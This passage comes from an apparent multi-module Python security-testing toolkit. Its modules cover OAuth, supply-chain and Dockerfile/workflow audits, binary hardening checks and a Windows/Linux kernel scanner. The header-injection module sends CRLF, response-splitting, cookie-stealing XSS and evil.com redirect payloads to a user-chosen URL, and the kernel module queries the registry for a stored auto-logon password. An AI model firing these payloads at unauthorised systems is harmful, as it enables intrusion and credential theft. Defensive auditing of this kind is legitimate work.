            out(f"    [+] MISSING STATE PARAMETER — CSRF vulnerable!", C.R + C.BOLD)
            vulns.append(('Missing State', 'CSRF on OAuth'))
        else:
            out(f"    [-] State parameter present", C.G)
    except:
        pass

    # 4. PKCE check
    out(f"\n  [4] PKCE (Proof Key for Code Exchange):", C.CY)
    try:
        test_url = f"{auth_url}?client_id={client_id}&redirect_uri={redirect_uri}&response_type=code&code_challenge=test&code_challenge_method=plain"
        r = requests.get(test_url, timeout=10, allow_redirects=False)
        if r.status_code in [200, 302]:
            out(f"    [+] PKCE accepted with weak method (plain)!", C.Y)
            vulns.append(('Weak PKCE', 'plain method accepted'))
        else:
            out(f"    [-] PKCE enforced or S256 required", C.G)
    except:
        pass

    # 5. Token endpoint security
    out(f"\n  [5] Token Endpoint Security:", C.CY)
    token_urls = [
        auth_url.replace('/authorize', '/token'),
        auth_url.replace('/oauth/authorize', '/oauth/token'),
        auth_url.split('/oauth')[0] + '/token',
    ]
    
    for token_url in token_urls:
        try:
            r = requests.post(token_url, data={
                'grant_type': 'authorization_code',
                'code': 'test',
                'redirect_uri': redirect_uri,
                'client_id': client_id,
            }, timeout=10)
            if r.status_code != 404:
                out(f"    [+] Token endpoint: {token_url}", C.Y)
                if 'error' in r.text:
                    out(f"        Error: {r.text[:80]}", C.DIM)
        except:
            pass

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  OAUTH SECURITY RESULTS", C.BOLD + C.CY)
    out(f"  Vulnerabilities: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Findings:", C.Y)
        for vtype, detail in vulns:
            out(f"    - [{vtype}] {detail}", C.R)
        out(f"\n  Remediation:", C.Y)
        out(f"  1. Validate redirect_uri strictly (whitelist)", C.W, indent=4)
        out(f"  2. Always use state parameter (CSRF protection)", C.W, indent=4)
        out(f"  3. Use PKCE with S256 method", C.W, indent=4)
        out(f"  4. Never use implicit flow in production", C.W, indent=4)
        out(f"  5. Validate client_secret server-side only", C.W, indent=4)

    Report.score("OAuth Security", max(0, 100 - len(vulns) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 64: SUPPLY CHAIN SECURITY AUDIT (Recon)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_supply_chain():
    """Audit project dependencies for known vulnerabilities and supply chain risks"""
    header("MODULE 64 — SUPPLY CHAIN SECURITY AUDIT")
    
    out("  Scan targets:", C.CY)
    out("  [1] Python (requirements.txt / Pipfile)", C.W)
    out("  [2] Node.js (package.json / package-lock.json)", C.W)
    out("  [3] Docker (Dockerfile)", C.W)
    out("  [4] GitHub Actions (.github/workflows/)", C.W)
    choice = input("  Select [1-4]: ").strip() or "1"

    path = input("  Project directory path (default=current): ").strip() or "."
    if not os.path.isdir(path):
        out(f"  [!] Directory not found: {path}", C.R)
        return

    out(f"\n  Scanning supply chain: {os.path.abspath(path)}\n", C.Y)
    vulns = []

    if choice == '1':
        # Python dependency audit
        out("  [*] Python Dependency Audit:", C.CY)
        req_files = ['requirements.txt', 'Pipfile', 'setup.py', 'pyproject.toml',
                    'setup.cfg', 'Pipfile.lock', 'requirements-dev.txt']
        
        found_files = [f for f in req_files if os.path.exists(os.path.join(path, f))]
        out(f"    Found: {', '.join(found_files) if found_files else 'None'}", C.W)
        
        for req_file in found_files:
            filepath = os.path.join(path, req_file)
            try:
                with open(filepath, 'r') as f:
                    content = f.read()
                
                # Check for known vulnerable packages
                risky_packages = {
                    'django': '< 3.2.14', 'flask': '< 2.2.5', 'requests': '< 2.31.0',
                    'urllib3': '< 2.0.6', 'pillow': '< 10.0.1', 'cryptography': '< 41.0.4',
                    'setuptools': '< 65.5.1', 'certifi': '< 2023.7.22',
                    'pyyaml': '< 6.0.1', 'werkzeug': '< 2.3.8',
                }
                
                lines = content.split('\n')
                for line in lines:
                    line = line.strip()
                    if not line or line.startswith('#'):
                        continue
                    for pkg, version in risky_packages.items():
                        if pkg.lower() in line.lower():
                            if '==' in line:
                                pkg_version = line.split('==')[1].strip()
                                out(f"    [!] {pkg}=={pkg_version} (known vuln: {version})", C.R)
                                vulns.append(('Vulnerable Package', f'{pkg}=={pkg_version}'))
                            elif '>=' not in line and '<' not in line:
                                out(f"    [!] {pkg}: No version pinned!", C.Y)
                                vulns.append(('Unpinned Version', pkg))
                
                # Check for suspicious packages (typosquatting)
                common_real = ['requests', 'flask', 'django', 'numpy', 'pandas',
                              'tensorflow', 'torch', 'scipy', 'matplotlib', 'sqlalchemy']
                for line in lines:
                    line = line.strip().split('==')[0].split('>=')[0].split('<=')[0].strip()
                    if line:
                        for real in common_real:
                            if line != real and len(line) > 3:
                                # Simple Levenshtein-like check
                                if sum(1 for a, b in zip(line.lower(), real) if a != b) <= 2 and abs(len(line) - len(real)) <= 2:
                                    out(f"    [!] Possible typosquat: '{line}' looks like '{real}'", C.R + C.BOLD)
                                    vulns.append(('Typosquatting Risk', f'{line} ~ {real}'))
            except Exception as e:
                out(f"    [!] Error reading {req_file}: {e}", C.R)

    elif choice == '2':
        # Node.js dependency audit
        out("  [*] Node.js Dependency Audit:", C.CY)
        pkg_file = os.path.join(path, 'package.json')
        
        if os.path.exists(pkg_file):
            try:
                with open(pkg_file, 'r') as f:
                    pkg = json.load(f)
                
                deps = {**pkg.get('dependencies', {}), **pkg.get('devDependencies', {})}
                out(f"    Total dependencies: {len(deps)}", C.W)
                
                # Known vulnerable packages
                risky_npm = {
                    'lodash': '< 4.17.21', 'express': '< 4.18.2',
                    'axios': '< 1.6.0', 'minimist': '< 1.2.8',
                    'node-fetch': '< 3.3.2', 'ws': '< 8.14.2',
                    'semver': '< 7.5.2', 'word-wrap': '< 1.2.4',
                    'jsonwebtoken': '< 9.0.0', 'tar': '< 6.2.0',
                }
                
                for dep, ver in deps.items():
                    if dep in risky_npm:
                        out(f"    [!] {dep}@{ver} (known vuln: {risky_npm[dep]})", C.R)
                        vulns.append(('Vulnerable npm', f'{dep}@{ver}'))
                    if '*' in ver or 'latest' in ver:
                        out(f"    [!] {dep}: Wildcard version!", C.Y)
                        vulns.append(('Wildcard Version', f'{dep}@{ver}'))
                
                # Check for postinstall scripts
                for dep, ver in deps.items():
                    dep_dir = os.path.join(path, 'node_modules', dep)
                    dep_pkg = os.path.join(dep_dir, 'package.json')
                    if os.path.exists(dep_pkg):
                        try:
                            with open(dep_pkg, 'r') as f:
                                dp = json.load(f)
                            scripts = dp.get('scripts', {})
                            if 'postinstall' in scripts or 'preinstall' in scripts:
                                script = scripts.get('postinstall', scripts.get('preinstall', ''))
                                out(f"    [!] {dep}: install script: {script[:50]}", C.R)
                                vulns.append(('Install Script', f'{dep}: {script[:50]}'))
                        except:
                            pass
                
                # Check for pre/post install in root
                root_scripts = pkg.get('scripts', {})
                for hook in ['preinstall', 'postinstall', 'prepare']:
                    if hook in root_scripts:
                        out(f"    [!] Root {hook}: {root_scripts[hook][:60]}", C.Y)
            except Exception as e:
                out(f"    [!] Error: {e}", C.R)
        else:
            out(f"    [-] package.json not found", C.Y)

    elif choice == '3':
        # Docker audit
        out("  [*] Docker Security Audit:", C.CY)
        dockerfile = os.path.join(path, 'Dockerfile')
        
        if os.path.exists(dockerfile):
            with open(dockerfile, 'r') as f:
                content = f.read()
            
            lines = content.split('\n')
            for i, line in enumerate(lines):
                line_stripped = line.strip()
                
                if line_stripped.startswith('FROM'):
                    image = line_stripped.split()[1] if len(line_stripped.split()) > 1 else ''
                    if ':latest' in image or ':' not in image:
                        out(f"    [!] Line {i+1}: Unpinned base image: {image}", C.R)
                        vulns.append(('Unpinned Image', image))
                    if 'root' not in content.lower() and 'USER' not in content:
                        out(f"    [!] No USER directive — runs as root!", C.R)
                        vulns.append(('Root User', 'No USER directive'))
                
                if 'ADD ' in line_stripped and 'http' not in line_stripped:
                    out(f"    [!] Line {i+1}: ADD instead of COPY: {line_stripped}", C.Y)
                
                if 'curl' in line_stripped or 'wget' in line_stripped:
                    if '|' in line_stripped and ('sh' in line_stripped or 'bash' in line_stripped):
                        out(f"    [!] Line {i+1}: Pipe to shell!", C.R + C.BOLD)
                        vulns.append(('Pipe to Shell', line_stripped[:50]))
                
                if '--mount=type=secret' not in line_stripped:
                    for secret in ['API_KEY', 'SECRET', 'PASSWORD', 'TOKEN', 'PRIVATE_KEY']:
                        if secret in line_stripped.upper() and 'ARG' not in line_stripped:
                            out(f"    [!] Line {i+1}: Hardcoded secret: {secret}", C.R)
                            vulns.append(('Hardcoded Secret', f'Line {i+1}: {secret}'))
        else:
            out(f"    [-] Dockerfile not found", C.Y)

    elif choice == '4':
        # GitHub Actions audit
        out("  [*] GitHub Actions Security Audit:", C.CY)
        workflow_dir = os.path.join(path, '.github', 'workflows')
        
        if os.path.isdir(workflow_dir):
            workflow_files = [f for f in os.listdir(workflow_dir) if f.endswith(('.yml', '.yaml'))]
            out(f"    Found {len(workflow_files)} workflow files", C.W)
            
            for wf in workflow_files:
                filepath = os.path.join(workflow_dir, wf)
                with open(filepath, 'r') as f:
                    content = f.read()
                
                # Check for dangerous patterns
                if 'pull_request_target' in content:
                    out(f"    [!] {wf}: pull_request_target (code injection risk)", C.R)
                    vulns.append(('Workflow Injection', f'{wf}: pull_request_target'))
                
                if '${{' in content and 'github.event' in content:
                    if 'issue_comment' in content or 'pull_request' in content:
                        out(f"    [!] {wf}: Expression injection via user input!", C.R)
                        vulns.append(('Expression Injection', wf))
                
                if 'actions/checkout' in content and 'ref:' in content:
                    if '${{ github.event' in content:
                        out(f"    [!] {wf}: Checkout with user-controlled ref", C.R)
                        vulns.append(('Ref Injection', wf))
                
                if 'GITHUB_TOKEN' in content and 'permissions' not in content:
                    out(f"    [!] {wf}: GITHUB_TOKEN without permission limits", C.Y)
                    vulns.append(('Excessive Permissions', wf))
        else:
            out(f"    [-] .github/workflows/ not found", C.Y)

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  SUPPLY CHAIN AUDIT RESULTS", C.BOLD + C.CY)
    out(f"  Vulnerabilities: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Findings:", C.Y)
        for vtype, detail in vulns[:10]:
            out(f"    - [{vtype}] {detail}", C.R)
        out(f"\n  Remediation:", C.Y)
        out(f"  1. Pin all dependency versions", C.W, indent=4)
        out(f"  2. Use lock files (package-lock.json, Pipfile.lock)", C.W, indent=4)
        out(f"  3. Run dependency scanners (npm audit, pip-audit, snyk)", C.W, indent=4)
        out(f"  4. Review install scripts before adding packages", C.W, indent=4)
        out(f"  5. Use minimal base images (distroless, alpine)", C.W, indent=4)

    Report.score("Supply Chain", max(0, 100 - len(vulns) * 10))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 65: HTTP HEADER INJECTION (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_header_injection():
    """Test for HTTP header injection (CRLF, response splitting, header manipulation)"""
    header("MODULE 65 — HTTP HEADER INJECTION")
    url = input("  Target URL with parameter (e.g. http://target/page?lang=en): ").strip()
    if not url.startswith('http'): url = 'https://' + url

    out(f"Testing HTTP header injection on {url}...\n", C.Y)
    vulns = []

    # 1. CRLF injection payloads
    out("  [1] CRLF Injection:", C.CY)
    crlf_payloads = [
        ('%0d%0aInjected-Header: true', 'Injected-Header'),
        ('%0d%0aSet-Cookie: injected=1', 'Set-Cookie'),
        ('%0d%0a%0d%0a<script>alert(1)</script>', '<script>'),
        ('%0aInjected-Header: true', 'Injected-Header'),
        ('%0dInjected-Header: true', 'Injected-Header'),
        ('\\r\\nInjected-Header: true', 'Injected-Header'),
        ('%E5%98%8A%E5%98%8DInjected-Header: true', 'Injected-Header'),  # Unicode CRLF
        ('%0d%0aContent-Length:0%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aInjected:true', 'Injected'),
    ]

    base_url = url.split('=')[0] + '=' if '=' in url else url + '?param='
    
    for payload, marker in crlf_payloads:
        try:
            test_url = base_url + payload
            r = requests.get(test_url, timeout=10, allow_redirects=False)
            
            headers_str = str(r.headers).lower()
            if marker.lower() in headers_str or 'injected' in headers_str:
                out(f"    [+] CRLF INJECTION: {payload[:50]}", C.R + C.BOLD)
                out(f"        Header injected: {marker}", C.Y)
                vulns.append(('CRLF Injection', payload[:50]))
            elif r.status_code in [500, 400]:
                out(f"    [+] Error response — server processes payload", C.Y)
            else:
                out(f"    [-] {payload[:40]}... -> Sanitized", C.DIM)
        except Exception as e:
            out(f"    [!] Error: {str(e)[:40]}", C.R)

    # 2. HTTP Response Splitting
    out(f"\n  [2] HTTP Response Splitting:", C.CY)
    split_payloads = [
        '%0d%0aContent-Type:text/html%0d%0a%0d%0a<html><body>Injected</body></html>',
        '%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type:text/html%0d%0a%0d%0a<html>Hijacked</html>',
        '%0d%0aLocation:https://evil.com%0d%0a%0d%0a',
    ]

    for payload in split_payloads:
        try:
            test_url = base_url + payload
            r = requests.get(test_url, timeout=10, allow_redirects=False)
            
            if 'injected' in r.text.lower() or 'hijacked' in r.text.lower():
                out(f"    [+] RESPONSE SPLITTING: Content injected!", C.R + C.BOLD)
                vulns.append(('Response Splitting', payload[:50]))
            elif r.headers.get('Location', '').startswith('https://evil.com'):
                out(f"    [+] Response Splitting via Location header!", C.R + C.BOLD)
                vulns.append(('Response Splitting', 'Location redirect'))
            else:
                out(f"    [-] No splitting detected", C.DIM)
        except:
            pass

    # 3. Header manipulation via common parameters
    out(f"\n  [3] Parameter-Based Header Injection:", C.CY)
    param_headers = [
        ('lang', '%0d%0aX-Injected:true'),
        ('redirect', 'https://evil.com%0d%0aSet-Cookie:session=hijacked'),
        ('return_url', '//evil.com%0d%0a'),
        ('next', 'https://evil.com'),
        ('url', 'javascript:alert(1)'),
        ('target', '%0d%0a%0d%0a<script>alert(document.cookie)</script>'),
    ]

    for param, value in param_headers:
        try:
            test_url = f"{url.split('?')[0]}?{param}={value}"
            r = requests.get(test_url, timeout=10, allow_redirects=False)
            
            if 'x-injected' in str(r.headers).lower():
                out(f"    [+] Header injection via '{param}'!", C.R)
                vulns.append(('Param Header Injection', param))
            elif r.status_code in [301, 302]:
                loc = r.headers.get('Location', '')
                if 'evil.com' in loc:
                    out(f"    [+] Open redirect via '{param}'!", C.R)
                    vulns.append(('Open Redirect', f'{param}={value[:30]}'))
            else:
                out(f"    [-] {param}: No effect", C.DIM)
        except:
            pass

    # 4. Host header injection
    out(f"\n  [4] Host Header Injection:", C.CY)
    host_payloads = [
        'evil.com', 'localhost', '127.0.0.1',
        'evil.com@target.com', 'target.com.evil.com',
    ]

    parsed = urlparse(url if '://' in url else f'https://{url}')
    base = f"{parsed.scheme}://{parsed.netloc}"
    
    for host in host_payloads:
        try:
            r = requests.get(base + parsed.path, headers={'Host': host},
                           timeout=10, allow_redirects=False)
            if r.status_code == 200 and host in r.text:
                out(f"    [+] Host header reflected: {host}", C.R)
                vulns.append(('Host Injection', host))
            elif r.status_code == 200:
                out(f"    [+] Host: {host} -> 200 (accepted)", C.Y)
            else:
                out(f"    [-] Host: {host} -> {r.status_code}", C.DIM)
        except:
            pass

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  HTTP HEADER INJECTION RESULTS", C.BOLD + C.CY)
    out(f"  Vulnerabilities: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Findings:", C.Y)
        for vtype, detail in vulns[:8]:
            out(f"    - [{vtype}] {detail}", C.R)
        out(f"\n  Remediation:", C.Y)
        out(f"  1. Sanitize all user input (strip \\r\\n)", C.W, indent=4)
        out(f"  2. URL-encode all parameter values", C.W, indent=4)
        out(f"  3. Use framework built-in header handling", C.W, indent=4)
        out(f"  4. Validate Host header against whitelist", C.W, indent=4)
        out(f"  5. Set strict Content-Type headers", C.W, indent=4)

    Report.score("Header Injection", max(0, 100 - len(vulns) * 15))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 66: BINARY EXPLOITATION TESTER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_binary_exploit():
    """Analyze binaries for exploitation vectors — buffer overflow, format string, ROP chains"""
    header("MODULE 66 — BINARY EXPLOITATION TESTER")
    filepath = input("  Path to binary file: ").strip()
    if not filepath or not os.path.exists(filepath):
        out("  [!] File not found!", C.R)
        return

    out(f"Analyzing binary: {filepath}\n", C.Y)
    vulns = []

    try:
        with open(filepath, 'rb') as f:
            data = f.read()

        file_size = len(data)
        out(f"  File size: {file_size:,} bytes", C.W)

        # 1. Check executable type
        out(f"\n  [1] Binary Type Detection:", C.CY)
        if data[:2] == b'MZ':
            out(f"    [+] PE (Windows) executable detected", C.G)
            bin_type = 'PE'
            # Parse PE headers
            try:
                pe_offset = struct.unpack('<I', data[60:64])[0]
                if data[pe_offset:pe_offset+2] == b'PE':
                    out(f"    [+] Valid PE signature at offset 0x{pe_offset:X}", C.G)
                    machine = struct.unpack('<H', data[pe_offset+4:pe_offset+6])[0]
                    machines = {0x14c: 'x86 (32-bit)', 0x8664: 'x86_64 (64-bit)', 0x1c0: 'ARM', 0xaa64: 'ARM64'}
                    out(f"    Architecture: {machines.get(machine, f'Unknown (0x{machine:X})')}", C.W)
                    
                    # Check for ASLR
                    opt_offset = pe_offset + 24
                    characteristics = struct.unpack('<H', data[pe_offset+22:pe_offset+24])[0]
                    dll_chars = struct.unpack('<H', data[opt_offset+70:opt_offset+72])[0] if len(data) > opt_offset+72 else 0
                    
                    if dll_chars & 0x0040:  # IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE
                        out(f"    [+] ASLR: Enabled (DYNAMIC_BASE)", C.G)
                    else:
                        out(f"    [+] ASLR: DISABLED — Exploitable!", C.R + C.BOLD)
                        vulns.append(('ASLR Disabled', 'No dynamic base'))
                    
                    if dll_chars & 0x0100:  # NX / DEP
                        out(f"    [+] DEP/NX: Enabled", C.G)
                    else:
                        out(f"    [+] DEP/NX: DISABLED — Stack executable!", C.R + C.BOLD)
                        vulns.append(('NX Disabled', 'Executable stack'))
                    
                    if not (dll_chars & 0x0400):  # SEH
                        out(f"    [+] SEH: Disabled", C.Y)
                        vulns.append(('SEH Disabled', 'No structured exception handling'))
                    
                    # Check SafeSEH / GS
                    if dll_chars & 0x0800:
                        out(f"    [+] AppContainer: Yes", C.G)
                    if not (dll_chars & 0x4000):  # Guard CF
                        out(f"    [+] Control Flow Guard: DISABLED!", C.R)
                        vulns.append(('No CFG', 'Control Flow Guard disabled'))
            except:
                out(f"    [!] Could not parse PE headers", C.Y)

        elif data[:4] == b'\x7fELF':
            out(f"    [+] ELF (Linux) executable detected", C.G)
            bin_type = 'ELF'
            # Parse ELF
            ei_class = data[4]
            arch = '32-bit' if ei_class == 1 else '64-bit' if ei_class == 2 else 'Unknown'
            out(f"    Architecture: {arch}", C.W)
            
            # Check for RELRO
            if b'GNU_RELRO' in data:
                out(f"    [+] RELRO: Partial (GNU_RELRO found)", C.Y)
            else:
                out(f"    [+] RELRO: DISABLED — GOT writable!", C.R + C.BOLD)
                vulns.append(('No RELRO', 'GOT overwrite possible'))
            
            # Check for stack canary
            if b'__stack_chk_fail' in data:
                out(f"    [+] Stack Canary: Present", C.G)
            else:
                out(f"    [+] Stack Canary: MISSING — Buffer overflow possible!", C.R + C.BOLD)
                vulns.append(('No Stack Canary', 'Buffer overflow exploitable'))
            
            # Check PIE
            if b'__libc_start_main' in data and ei_class == 2:
                # Check if ET_DYN (shared object / PIE)
                e_type = struct.unpack('<H', data[16:18])[0]
                if e_type == 3:  # ET_DYN
                    out(f"    [+] PIE: Enabled (position-independent)", C.G)
                else:
                    out(f"    [+] PIE: DISABLED — Fixed addresses!", C.R + C.BOLD)
                    vulns.append(('No PIE', 'Fixed base address'))
        else:
            out(f"    [-] Unknown binary format", C.Y)
            bin_type = 'Unknown'

        # 2. Dangerous function detection
        out(f"\n  [2] Dangerous Function Detection:", C.CY)
        dangerous_funcs = {
            'Buffer Overflow': [b'strcpy', b'strcat', b'gets', b'scanf', b'sprintf',
                               b'vsprintf', b'read', b'fgets'],
            'Format String': [b'printf', b'fprintf', b'sprintf', b'snprintf',
                             b'vprintf', b'vfprintf'],
            'Integer Overflow': [b'atoi', b'atol', b'atoll', b'strtol'],
            'Command Injection': [b'system', b'exec', b'popen', b'execl', b'execv',
                                  b'execlp', b'execvp', b'shell'],
            'Use After Free': [b'free', b'realloc', b'delete'],
            'Race Condition': [b'tmpnam', b'tempnam', b'mktemp'],
        }

        for category, funcs in dangerous_funcs.items():
            found = [f.decode('ascii', errors='ignore') for f in funcs if f in data]
            if found:
                out(f"    [{category}] Found: {', '.join(found)}", C.R)
                vulns.append((f'Dangerous {category}', ', '.join(found[:3])))
            else:
                out(f"    [{category}] None found", C.G)

        # 3. Strings analysis
        out(f"\n  [3] Sensitive String Analysis:", C.CY)
        # Extract printable strings
        strings = re.findall(b'[\x20-\x7e]{6,}', data)
        out(f"    Total strings found: {len(strings)}", C.W)
        
        sensitive_patterns = [
            (b'password', 'Hardcoded password'),
            (b'secret', 'Secret value'),
            (b'api_key', 'API key'),
            (b'token', 'Token'),
            (b'private_key', 'Private key'),
            (b'admin', 'Admin reference'),
            (b'/etc/passwd', 'Passwd file access'),
            (b'/etc/shadow', 'Shadow file access'),
            (b'/bin/sh', 'Shell access'),
            (b'/bin/bash', 'Bash access'),
            (b'cmd.exe', 'CMD access'),
            (b'powershell', 'PowerShell'),
        ]

        for pattern, desc in sensitive_patterns:
            matches = [s for s in strings if pattern.lower() in s.lower()]
            if matches:
                out(f"    [+] {desc}: {len(matches)} occurrence(s)", C.Y)
                out(f"        Example: {matches[0][:60].decode('ascii', errors='ignore')}", C.DIM)
                if 'password' in pattern.decode() or 'key' in pattern.decode() or 'secret' in pattern.decode():
                    vulns.append((desc, matches[0][:40].decode('ascii', errors='ignore')))

        # 4. Entropy analysis (packed/encrypted sections)
        out(f"\n  [4] Section Entropy Analysis:", C.CY)
        chunk_size = max(1024, file_size // 10)
        for i in range(min(10, file_size // chunk_size)):
            chunk = data[i*chunk_size:(i+1)*chunk_size]
            byte_counts = [chunk.count(b) for b in range(256)]
            entropy = -sum((c/len(chunk)) * math.log2(c/len(chunk)) for c in byte_counts if c > 0)
            
            offset = i * chunk_size
            if entropy > 7.5:
                out(f"    [!] Section 0x{offset:06X}: Entropy {entropy:.2f} — ENCRYPTED/PACKED!", C.R)
                vulns.append(('Packed Section', f'Offset 0x{offset:X}, entropy {entropy:.2f}'))
            elif entropy > 6.5:
                out(f"    [!] Section 0x{offset:06X}: Entropy {entropy:.2f} — Compressed?", C.Y)
            elif entropy < 0.5:
                out(f"    [-] Section 0x{offset:06X}: Entropy {entropy:.2f} — Empty/padding", C.DIM)
            else:
                out(f"    [-] Section 0x{offset:06X}: Entropy {entropy:.2f} — Normal code", C.W)

    except Exception as e:
        out(f"  [!] Error analyzing binary: {e}", C.R)

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  BINARY EXPLOITATION RESULTS", C.BOLD + C.CY)
    out(f"  Vulnerabilities: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Findings:", C.Y)
        for vtype, detail in vulns[:10]:
            out(f"    - [{vtype}] {detail}", C.R)
        out(f"\n  Exploit Potential:", C.R + C.BOLD)
        has_aslr = any('ASLR' in v[0] for v in vulns)
        has_nx = any('NX' in v[0] or 'DEP' in v[0] for v in vulns)
        has_canary = any('Canary' in v[0] for v in vulns)
        
        if has_aslr and has_nx and has_canary:
            out(f"    [+] FULL EXPLOIT CHAIN: No ASLR + No NX + No Canary = Easy RCE!", C.R + C.BOLD)
        elif has_aslr and has_nx:
            out(f"    [+] ROP chain possible: No ASLR + Executable stack", C.R)
        elif has_canary:
            out(f"    [+] Stack overflow possible: No canary protection", C.R)

    Report.score("Binary Exploit", max(0, 100 - len(vulns) * 8))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 67: KERNEL VULNERABILITY SCANNER (Forensics)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_kernel_vuln():
    """Scan OS kernel for known vulnerabilities and dangerous configurations"""
    header("MODULE 67 — KERNEL VULNERABILITY SCANNER")
    out("[!] Scanning YOUR system kernel for vulnerabilities\n", C.Y)
    vulns = []

    # 1. System information
    out("  [1] System Information:", C.CY)
    import platform
    sys_info = {
        'OS': platform.system(),
        'Version': platform.version(),
        'Release': platform.release(),
        'Machine': platform.machine(),
        'Processor': platform.processor(),
        'Python': platform.python_version(),
    }
    for k, v in sys_info.items():
        out(f"    {k}: {v}", C.W)

    if sys.platform == 'win32':
        # 2. Windows kernel checks
        out(f"\n  [2] Windows Kernel Security:", C.CY)
        
        # Check build number
        build = platform.version().split('.')[-1] if '.' in platform.version() else '0'
        out(f"    Build: {build}", C.W)
        
        # Known vulnerable builds
        vuln_builds = {
            '10240': ('Windows 10 RTM', 'Multiple privilege escalation CVEs'),
            '10586': ('Windows 10 1511', 'CVE-2016-0189 Win32k'),
            '14393': ('Windows 10 1607', 'CVE-2017-0213 COM'),
            '15063': ('Windows 10 1703', 'CVE-2017-8685 ALPC'),
            '16299': ('Windows 10 1709', 'CVE-2018-0833 Win32k'),
            '17134': ('Windows 10 1803', 'CVE-2019-0803 Win32k'),
            '17763': ('Windows 10 1809', 'CVE-2019-1132 Win32k'),
            '18362': ('Windows 10 1903', 'CVE-2020-0668 Win32k'),
            '18363': ('Windows 10 1909', 'CVE-2020-0796 SMBGhost'),
            '19041': ('Windows 10 2004', 'CVE-2020-1350 DNS SIGRed'),
        }
        
        for vb, (name, cve) in vuln_builds.items():
            if int(build) <= int(vb):
                out(f"    [+] VULNERABLE: {name} — {cve}", C.R + C.BOLD)
                vulns.append(('Kernel Vuln', f'{name}: {cve}'))

        # Check Credential Guard / HVCI
        out(f"\n  [3] Security Features:", C.CY)
        try:
            result = subprocess.run(['powershell', '-Command',
                'Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\\Microsoft\\Windows\\DeviceGuard'],
                capture_output=True, text=True, timeout=10)
            if 'CodeIntegrityPolicyEnforcementStatus' in result.stdout:
                out(f"    [+] HVCI: Status available", C.G)
            else:
                out(f"    [!] HVCI: Cannot determine (possibly disabled)", C.Y)
                vulns.append(('HVCI Unknown', 'Hypervisor Code Integrity'))
        except:
            out(f"    [!] DeviceGuard check failed", C.Y)

        # Check for dangerous services
        out(f"\n  [4] Dangerous Services:", C.CY)
        dangerous_services = [
            ('Spooler', 'Print Spooler — PrintNightmare CVE-2021-34527'),
            ('W32Time', 'Windows Time — CVE-2014-8492'),
            ('RpcSs', 'RPC — MS08-067 style exploits'),
            ('RemoteRegistry', 'Remote Registry — Information disclosure'),
            ('WinRM', 'WinRM — Remote management attack surface'),
            ('Fax', 'Fax service — CVE-2021-1675 PrintNightmare'),
        ]
        
        try:
            result = subprocess.run(['sc', 'query', 'type=', 'service', 'state=', 'running'],
                                   capture_output=True, text=True, timeout=10)
            for svc_name, desc in dangerous_services:
                if f'SERVICE_NAME: {svc_name}' in result.stdout:
                    out(f"    [+] RUNNING: {svc_name} — {desc}", C.R)
                    vulns.append(('Dangerous Service', f'{svc_name}: {desc}'))
                else:
                    out(f"    [-] {svc_name}: Not running", C.G)
        except:
            pass

        # Check auto-logon
        out(f"\n  [5] Auto-Logon Check:", C.CY)
        try:
            result = subprocess.run(['reg', 'query',
                'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon',
                '/v', 'AutoAdminLogon'],
                capture_output=True, text=True, timeout=5)
            if '1' in result.stdout:
                out(f"    [+] AUTO-LOGON ENABLED — Credentials stored in plaintext!", C.R + C.BOLD)
                vulns.append(('Auto-Logon', 'Credentials in registry'))
                
                # Try to read password
                result2 = subprocess.run(['reg', 'query',
                    'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon',
                    '/v', 'DefaultPassword'],
                    capture_output=True, text=True, timeout=5)
                if 'DefaultPassword' in result2.stdout:
                    out(f"    [+] PLAINTEXT PASSWORD FOUND IN REGISTRY!", C.R + C.BOLD)
                    vulns.append(('Plaintext Password', 'Auto-logon password in registry'))
            else:
                out(f"    [-] Auto-logon disabled", C.G)
        except:
            out(f"    [-] Could not check auto-logon", C.DIM)

        # Check LSA Protection
        out(f"\n  [6] LSA Protection:", C.CY)
        try:
            result = subprocess.run(['reg', 'query',
                'HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa',
                '/v', 'RunAsPPL'],
                capture_output=True, text=True, timeout=5)
            if '0x1' in result.stdout:
                out(f"    [+] LSA Protected Process: Enabled", C.G)
            else:
                out(f"    [+] LSA Protected Process: DISABLED — Mimikatz possible!", C.R)
                vulns.append(('LSA Unprotected', 'Credential dumping possible'))
        except:
            out(f"    [+] LSA Protected Process: Not set (DISABLED)", C.R)
            vulns.append(('LSA Unprotected', 'Credential dumping possible'))

    else:
        # Linux kernel checks
        out(f"\n  [2] Linux Kernel Security:", C.CY)
        
        # Check kernel version for known CVEs
        kernel_ver = platform.release()
        out(f"    Kernel: {kernel_ver}", C.W)
        
        linux_cves = [
